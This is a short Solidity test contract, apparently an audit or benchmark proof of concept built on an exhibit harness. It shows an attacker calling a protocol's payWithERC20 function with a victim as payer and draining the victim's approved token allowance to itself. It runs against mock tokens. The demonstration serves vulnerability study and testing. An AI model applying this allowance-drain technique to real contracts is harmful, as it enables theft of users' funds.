// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_526_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xCAFE);
        address attacker = address(0xBEEF);
        uint256 amount = 100e18;

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        mockToken.mint(victim, amount);

        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not drain victim allowance");
        assertEq(mockToken.balanceOf(victim), 0, "victim funds not drained");
    }
}
